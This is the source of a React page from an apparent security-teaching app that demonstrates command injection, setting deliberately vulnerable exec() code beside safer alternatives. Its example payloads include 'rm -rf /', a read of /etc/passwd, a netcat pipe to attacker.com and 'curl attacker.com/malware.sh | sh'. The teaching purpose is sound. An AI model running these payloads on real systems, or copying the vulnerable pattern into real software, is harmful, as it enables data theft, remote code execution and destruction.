"use client";

import { useState } from "react";
import Link from "next/link";

export default function CommandInjectionPage() {
  const [command, setCommand] = useState("");
  const [result, setResult] = useState("");

  const handleVulnerableExecute = async () => {
    const response = await fetch("/api/execute", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ command }),
    });
    const data = await response.json();
    setResult(data.output || data.error);
  };

  return (
    <div className="min-h-screen bg-gradient-to-br from-gray-900 via-gray-800 to-gray-900 text-white p-8">
      <Link
        href="/"
        className="inline-block mb-6 text-blue-400 hover:text-blue-300"
      >
        ← Back to Home
      </Link>

      <div className="max-w-4xl mx-auto">
        <h1 className="text-4xl font-bold mb-4">Command Injection</h1>
        <p className="text-gray-300 mb-4">
          Command injection allows attackers to execute arbitrary system
          commands.
        </p>
        <div className="bg-yellow-500/10 border border-yellow-500/30 rounded-lg px-4 py-3 mb-8">
          <p className="text-yellow-400 text-sm">
            Try:{" "}
            <code className="bg-gray-800 px-2 py-1 rounded">
              file.txt; ls -la
            </code>{" "}
            or{" "}
            <code className="bg-gray-800 px-2 py-1 rounded">
              file.txt && cat /etc/passwd
            </code>
          </p>
        </div>

        <div className="grid md:grid-cols-2 gap-6">
          <div className="bg-red-900/20 border border-red-500/30 rounded-lg p-6">
            <h2 className="text-2xl font-bold mb-4 text-red-400">
              ❌ Vulnerable Code
            </h2>
            <div className="mb-4">
              <input
                type="text"
                value={command}
                onChange={(e) => setCommand(e.target.value)}
                className="w-full p-2 bg-gray-800 border border-gray-700 rounded text-white mb-2"
                placeholder="Enter filename..."
              />
              <button
                onClick={handleVulnerableExecute}
                className="w-full bg-red-600 hover:bg-red-700 px-4 py-2 rounded"
              >
                Read File (Vulnerable)
              </button>
            </div>
            {result && (
              <pre className="bg-gray-800 p-4 rounded text-xs overflow-x-auto">
                {result}
              </pre>
            )}
            <div className="mt-4 text-sm text-gray-400">
              <p className="font-bold text-red-400 mb-2">
                Why it's vulnerable:
              </p>
              <code className="text-xs block bg-gray-800 p-2 rounded whitespace-pre-wrap">
                {`// VULNERABLE CODE:
import { exec } from 'child_process'

const filename = req.body.command
const cmd = \`cat \${filename}\`

exec(cmd, (error, stdout) => {
  res.json({ output: stdout })
})

// Attack examples:
// file.txt; rm -rf /
// file.txt && cat /etc/passwd
// file.txt | nc attacker.com 4444
// file.txt \`whoami\`
// $(curl attacker.com/malware.sh | sh)`}
              </code>
            </div>
          </div>

          <div className="bg-green-900/20 border border-green-500/30 rounded-lg p-6">
            <h2 className="text-2xl font-bold mb-4 text-green-400">
              ✅ Secure Code
            </h2>
            <div className="bg-gray-800 p-4 rounded mb-4">
              <p className="text-sm text-green-400">✓ Using file system APIs</p>
              <p className="text-sm text-green-400">✓ No shell execution</p>
              <p className="text-sm text-green-400">✓ Input validation</p>
            </div>
            <div className="text-sm text-gray-400">
              <p className="font-bold text-green-400 mb-2">
                Defense mechanisms:
              </p>
              <code className="text-xs block bg-gray-800 p-2 rounded whitespace-pre-wrap">
                {`// 1. USE APIS INSTEAD OF SHELL:
import fs from 'fs/promises'

const content = await fs.readFile(
  filename, 
  'utf-8'
)

// 2. IF SHELL IS NECESSARY:
import { execFile } from 'child_process'
import { promisify } from 'util'

const execFileAsync = promisify(execFile)
const { stdout } = await execFileAsync(
  'cat',           // Command
  [filename],      // Arguments array
  { shell: false } // No shell!
)

// 3. INPUT VALIDATION:
const safeName = /^[a-zA-Z0-9._-]+$/
if (!safeName.test(filename)) {
  throw new Error('Invalid filename')
}

// 4. WHITELIST COMMANDS:
const allowedCommands = ['ls', 'cat', 'pwd']
if (!allowedCommands.includes(cmd)) {
  throw new Error('Command not allowed')
}

// 5. ESCAPE SPECIAL CHARACTERS:
import { spawn } from 'child_process'
const child = spawn('command', [arg1, arg2])
// spawn doesn't use shell by default`}
              </code>
            </div>
          </div>
        </div>

        <div className="mt-8 bg-gray-800/50 border border-gray-700 rounded-lg p-6">
          <h3 className="text-xl font-bold mb-4">
            Command Injection Techniques
          </h3>
          <ul className="space-y-2 text-gray-300">
            <li>
              <strong>Command Chaining:</strong> ; && || |
            </li>
            <li>
              <strong>Command Substitution:</strong> $(command) or `command`
            </li>
            <li>
              <strong>Redirection:</strong> {">"} {">>"} {"<"}
            </li>
            <li>
              <strong>Background Execution:</strong> &
            </li>
            <li>
              <strong>Newline Injection:</strong> \n or %0a
            </li>
          </ul>

          <h3 className="text-xl font-bold mb-4 mt-6">Best Practices</h3>
          <ul className="space-y-2 text-gray-300">
            <li>✓ Never use exec() or eval() with user input</li>
            <li>✓ Use native APIs instead of shell commands</li>
            <li>✓ Use execFile() or spawn() without shell</li>
            <li>✓ Whitelist allowed commands</li>
            <li>✓ Validate and sanitize all inputs</li>
            <li>✓ Run with least privilege</li>
            <li>✓ Use containerization/sandboxing</li>
            <li>✓ Log all command executions</li>
          </ul>
        </div>
      </div>
    </div>
  );
}
